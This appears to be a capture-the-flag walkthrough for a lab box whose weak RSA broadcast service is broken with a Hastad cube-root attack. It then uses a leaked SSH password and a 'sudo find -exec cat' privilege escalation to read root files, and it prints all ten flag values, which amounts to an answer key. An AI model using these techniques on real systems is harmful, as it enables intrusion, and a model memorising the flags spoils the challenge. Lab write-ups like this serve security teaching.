# Ironveil Systems -- Broadcast: live-platform walkthrough

Verified 2026-12-17 against a real instance provisioned through
`ctf-orchestrator`'s own `/instances` API (docker backend), with a
throwaway `team_secret`. No bugs found -- every one of the 10 flags
works end to end over the real network, including two genuine Hastad
broadcast attacks (CRT + exact integer cube root, zero private-key
knowledge, zero factoring).

## Verified chain

```
docker build -t ctf-boxes/ironveil-legendary-broadcast:latest -f docker/Dockerfile .
docker run -d -e CTF_SECRET=<team_secret> -p 7443:7443 -p 22:22 ctf-boxes/ironveil-legendary-broadcast:latest
```

**Flags 1, 3** -- plain recon:
```
connect -> banner: Recon flag: HLC{9dc769262d}
STATUS            -> Flag: HLC{4f21d2ad2e}
```

**Flag 4** -- real Hastad broadcast attack, minimal 3-recipient `TEST`
round. `broadcastd` encrypts the SAME message to every recipient with
textbook RSA, e=3, no padding, each recipient its own modulus N_i.
Collect 3 (N_i, C_i) pairs, CRT-combine, take the exact integer cube
root -- no key ever read or guessed:
```
python3 scripts/hastad_attack.py <host> 7443 TEST
# -> BCAST-TEST-OK:HLC{6957bb02d9}
```

**Flag 5** -- the same attack against the real 5-recipient `OPS`
firmware-update broadcast:
```
python3 scripts/hastad_attack.py <host> 7443 OPS
# -> FIRMWARE-UPDATE-CMD, AUTH USER: svc_broadcast
#    AUTH PASS: Hastad-NoPad-E3!, FLAG: HLC{3a64081ff7}
```

**Flag 2** -- `strings` on the stripped binary, via the leaked SSH
credential:
```
ssh svc_broadcast@<host>   # password: Hastad-NoPad-E3!
strings /opt/broadcastd | grep HLC   # -> HLC{63818ba903}
```

**Flags 6, 7** -- plain files in the service account's home:
```
cat user.txt    # HLC{bf10fc93e2}
cat notes.txt   # states Flag 7 directly: HLC{9a74984e38}
                # also discloses: passwordless sudo on /usr/bin/find
```

**Flags 8, 9, 10** -- GTFOBins `find` privilege escalation to root:
```
sudo find /var/log/broadcast_ops.log -exec cat {} \;   # HLC{fe1a72d6cb}
sudo find /root/audit_notes.txt -exec cat {} \;         # HLC{6dde6b3038}
sudo find /root/root.txt -exec cat {} \;                # HLC{ce201ec38e}
```

All 10 values were cross-checked against
`HMAC-SHA256(team_secret, f"{box_id}:{n}").hexdigest()[:10]` computed
independently in Python -- exact match for every flag, confirming
these validate correctly against the real platform's
`ctf-platform/app/flags.py:expected_flag()`.
